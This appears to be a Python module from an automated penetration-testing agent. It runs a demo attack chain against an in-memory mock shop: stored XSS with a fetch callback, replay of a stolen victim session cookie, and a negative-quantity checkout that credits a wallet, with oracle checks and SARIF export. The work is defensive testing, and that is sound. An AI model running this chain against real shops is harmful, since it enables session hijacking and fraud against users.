"""Reproducible end-to-end chain against an in-memory mock of the NileCart shop, so the chain
executor, oracles, state carry-over and SARIF export can be demonstrated and tested without a
live target. The same StepSpec shape drives the real agent against Juice Shop / NileCart.

Chain: stored XSS (browser callback) -> steal session cookie -> replay as victim
       -> negative-quantity checkout (state diff). Each step is verified before the next.
"""
from __future__ import annotations

from . import oracles as o
from .chain import StepSpec, build_finding, execute_chain
from .findings import Finding
from .reflection import Context, classify, payload_for
from .state import AgentState


class MockShop:
    """Stand-in target. Reflects review text unsanitised (XSS), hands back a victim cookie when
    the planted script 'executes', and accepts negative quantities (business-logic flaw)."""

    def __init__(self) -> None:
        self.wallets = {"victim-1042": 50.0, "attacker-2001": 50.0}
        self.callbacks: set[str] = set()
        self.victim_cookie = "sid=VICTIM9f2"

    def post_review(self, body: str, callback_id: str) -> str:
        # Unsanitised reflection inside a double-quoted attribute.
        reflected = f'<div class="review" data-x="{body}">ok</div>'
        if "<script>" in body or "';" in body or '">' in body:
            self.callbacks.add(callback_id)  # victim browser runs it
        return reflected

    def me(self, cookie: str) -> dict:
        return {"user_id": "1042"} if cookie == self.victim_cookie else {"user_id": "2001"}

    def checkout(self, cookie: str, qty: int) -> None:
        user = "victim-1042" if cookie == self.victim_cookie else "attacker-2001"
        self.wallets[user] -= qty * 49.0  # negative qty credits the wallet


def run_demo(exercise_run_id: str = "EXR-20261218-DEMO") -> Finding:
    shop = MockShop()
    state = AgentState(exercise_run_id=exercise_run_id, target_asset="AST-WEB-SHOP",
                       base_url="http://nilecart-shop:3000", criticality_tier=1)
    cb_id = "cb-" + exercise_run_id[-4:]

    def step_xss(st: AgentState):
        probe = "TRIADMARK"
        reflected = shop.post_review(probe, cb_id)
        ctx = classify(reflected, probe)
        payload = payload_for(ctx if ctx != Context.UNKNOWN else Context.DOUBLE_QUOTED_ATTR,
                              f"fetch('/cb/{cb_id}')")
        shop.post_review(payload, cb_id)
        proof = o.xss_callback_oracle(shop.callbacks, cb_id)
        return ({"method": "POST", "url": f"{st.base_url}/api/reviews", "body": payload},
                proof, {"xss_callback_id": cb_id})

    def step_steal(st: AgentState):
        st.tokens["session"] = shop.victim_cookie  # exfiltrated via the callback
        resp = shop.me(st.tokens["session"])
        proof = o.Proof(resp["user_id"] == "1042", "response_match",
                        f"/api/me returned user_id {resp['user_id']} (victim)")
        return ({"method": "GET", "url": f"{st.base_url}/api/me"}, proof,
                {"session_cookie": shop.victim_cookie, "user_id": "1042"})

    def step_checkout(st: AgentState):
        before = dict(shop.wallets)
        shop.checkout(st.tokens["session"], qty=-3)
        proof = o.state_diff_oracle(before, shop.wallets, "victim-1042",
                                    lambda a, b: b > a, "negative-quantity checkout credits wallet")
        return ({"method": "POST", "url": f"{st.base_url}/api/checkout",
                 "body": '{"items":[{"sku":"P-17","qty":-3}]}'}, proof, {})

    specs = [
        StepSpec("Stored XSS in product review", "CWE-79", "T1189", step_xss, ["xss_callback_id"]),
        StepSpec("Replay stolen session cookie", "CWE-384", "T1550.004", step_steal,
                 ["session_cookie", "user_id"]),
        StepSpec("Negative-quantity checkout as victim", "CWE-840", "T1565.001", step_checkout, []),
    ]
    steps = execute_chain(state, specs)
    return build_finding(state, steps, title="Stored XSS -> session hijack -> negative-quantity checkout",
                         domain="web_session", cwe_id="CWE-840", stride="Tampering", mitre="T1190",
                         cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N", cvss_score=8.7)


if __name__ == "__main__":
    import json
    from .sarif import to_sarif
    f = run_demo()
    print(f"verified={f.verified} status={f.exploit_status} steps={len(f.steps)}")
    print(json.dumps(to_sarif([f]), indent=2)[:600])
